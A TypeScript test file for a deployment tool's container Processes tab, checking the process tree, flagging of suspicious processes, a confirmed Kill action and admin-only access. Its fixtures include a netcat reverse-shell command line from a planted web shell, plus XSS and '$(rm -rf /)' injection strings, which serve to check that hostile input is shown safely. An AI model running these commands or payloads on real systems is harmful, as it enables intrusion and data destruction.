import type { ContainerSummary } from '@shared/deploy/protocol/generated/Runova.ServerCore.Contracts';
import { FakeCore } from '@shared/deploy/testing/fakeCore';
import type {
  DeployContainerProcessesInput,
  DeployKillProcessInput,
  ProcessNodeInfo,
} from '@shared/deployProcessWatchTypes';
import { fireEvent, screen, waitFor, within } from '@testing-library/react';
import { describe, expect, it, vi } from 'vitest';
import { ConfirmDialogHost } from '@/components/ConfirmDialog';
import { renderWithProviders } from '../../../../../../test/renderer/renderWithProviders';
import { placeNodes } from './ProcessTree';

/**
 * A container's Processes tab (T038): the tree indented under each parent, a flagged process with
 * its reasons, user, CPU and a command line cut short with a copy button, Kill behind a
 * confirmation that says the site stays up, no Kill on the main process, a hostile command line
 * drawn as text, and the Admins-only, loading and error states.
 */

const toast = vi.hoisted(() => ({ success: vi.fn(), error: vi.fn() }));
vi.mock('sonner', () => ({ toast }));

const { ContainerProcessesTab } = await import('./ContainerProcessesTab');

function setup() {
  const core = new FakeCore();
  const container = core.docker.find('shop-web-1');
  if (!container) throw new Error('no container');
  const bridge = {
    'deployProcessWatch.tree': vi.fn(async (input: DeployContainerProcessesInput) =>
      structuredClone(
        core.processWatch.tree(input.container ? { container: input.container } : {}),
      ),
    ),
    'deployProcessWatch.kill': vi.fn(async (input: DeployKillProcessInput) =>
      structuredClone(
        core.processWatch.kill({
          ...(input.container ? { container: input.container } : {}),
          pid: input.pid,
          startTicks: input.startTicks,
        }),
      ),
    ),
  };
  return { core, summary: container.summary, bridge };
}

function renderTab(
  bridge: Record<string, unknown>,
  summary: Pick<ContainerSummary, 'id' | 'name' | 'state'>,
  canRead = true,
) {
  return renderWithProviders(
    <>
      <ContainerProcessesTab serverId="srv-1" container={summary} canRead={canRead} active />
      <ConfirmDialogHost />
    </>,
    { route: '/deploy?server=srv-1&view=containers', bridge },
  );
}

describe('ContainerProcessesTab', () => {
  it('draws the tree with the main process marked and no Kill on it', async () => {
    const { summary, bridge } = setup();
    renderTab(bridge, summary);

    const tree = await screen.findByRole('list', { name: 'Processes' });
    const rows = within(tree).getAllByRole('listitem');
    expect(rows.map((row) => row.getAttribute('data-pid'))).toHaveLength(3);
    const main = rows.find((row) => within(row).queryByText('Main process'));
    expect(main).toBeDefined();
    expect(within(main as HTMLElement).queryByRole('button', { name: /^Kill/ })).toBeNull();
    expect(within(main as HTMLElement).getByText("nginx -g 'daemon off;'")).toBeTruthy();
  });

  it('shows a flagged process with its reasons, user and connection, and kills it after a yes', async () => {
    const { core, summary, bridge } = setup();
    const planted = core.processWatch.plantWebShell('shop-web-1');
    renderTab(bridge, summary);

    const shell = (await screen.findByText('php-fpm started a shell')).closest('li') as HTMLElement;
    expect(shell.getAttribute('data-flagged')).toBe('true');
    expect(within(shell).getByText('www-data')).toBeTruthy();
    expect(within(shell).getByText("sh -c 'nc 203.0.113.9 4444 -e /bin/sh'")).toBeTruthy();
    expect(screen.getByText(/172\.18\.0\.3:41000 → 203\.0\.113\.9:4444/)).toBeTruthy();

    fireEvent.click(within(shell).getByRole('button', { name: `Kill sh (PID ${planted.pid})` }));
    const dialog = await screen.findByRole('dialog', { name: `Kill sh (PID ${planted.pid})?` });
    expect(dialog.textContent).toMatch(/shop-web-1 and its main process keep running/);
    fireEvent.click(within(dialog).getByRole('button', { name: 'Kill process' }));

    await waitFor(() => expect(bridge['deployProcessWatch.kill']).toHaveBeenCalledTimes(1));
    expect(bridge['deployProcessWatch.kill'].mock.calls[0]?.[0]).toEqual({
      serverId: 'srv-1',
      container: summary.id,
      pid: planted.pid,
      startTicks: planted.startTicks,
    });
    await waitFor(() =>
      expect(toast.success).toHaveBeenCalledWith(expect.stringMatching(/^Killed sh/)),
    );
  });

  it('draws a hostile command line as text, quoted, never as markup', async () => {
    const { core, summary, bridge } = setup();
    core.processWatch.planted.set(summary.id, [
      {
        pid: 30_000,
        parentPid: 1,
        startTicks: 5,
        name: '<b>x</b>',
        argv: ['sh', '-c', '<img src=x onerror=alert(1)>', '$(rm -rf /)', 'a\nb'],
        argvTruncated: true,
        exeDeleted: false,
        uid: 0,
        user: 'root',
        startedAtUnixMs: 0,
        main: false,
        reasons: [{ rule: 'downloadToShell', text: '<script>alert(1)</script>' }],
        connections: [],
      } satisfies ProcessNodeInfo,
    ]);
    const { container } = renderTab(bridge, summary);

    await screen.findByText('<script>alert(1)</script>');
    expect(container.querySelector('img, script, b')).toBeNull();
    expect(screen.getByText('<b>x</b>')).toBeTruthy();
    expect(
      screen.getByText("sh -c '<img src=x onerror=alert(1)>' '$(rm -rf /)' 'a\\nb'"),
    ).toBeTruthy();
    expect(screen.getByText('The command line was cut short by the core.')).toBeTruthy();
  });

  it('says it is for Admins and reads nothing for anyone else', () => {
    const { summary, bridge } = setup();
    renderTab(bridge, summary, false);

    expect(screen.getByText(/Reading processes is for Admins/)).toBeTruthy();
    expect(bridge['deployProcessWatch.tree']).not.toHaveBeenCalled();
  });

  it("shows the core's problem with a way to try again", async () => {
    const { summary } = setup();
    const bridge = {
      'deployProcessWatch.tree': vi.fn(async () => {
        throw new Error('That container is not running.');
      }),
    };
    renderTab(bridge, summary);

    expect(await screen.findByText(/That container is not running/)).toBeTruthy();
    expect(screen.getByRole('button', { name: /Try again/ })).toBeTruthy();
  });
});

describe('placeNodes', () => {
  const at = (pid: number, parentPid: number) => ({ pid, parentPid }) as ProcessNodeInfo;

  it('puts each process under its parent, siblings by pid, and orphans at the top', () => {
    const placed = placeNodes([at(12, 10), at(10, 1), at(11, 10), at(99, 50), at(13, 12)]);

    expect(placed.map(({ node, depth }) => [node.pid, depth])).toEqual([
      [10, 0],
      [11, 1],
      [12, 1],
      [13, 2],
      [99, 0],
    ]);
  });

  it('survives a loop the kernel would never make', () => {
    expect(placeNodes([at(5, 6), at(6, 5)]).map(({ node }) => node.pid)).toEqual([5, 6]);
  });
});
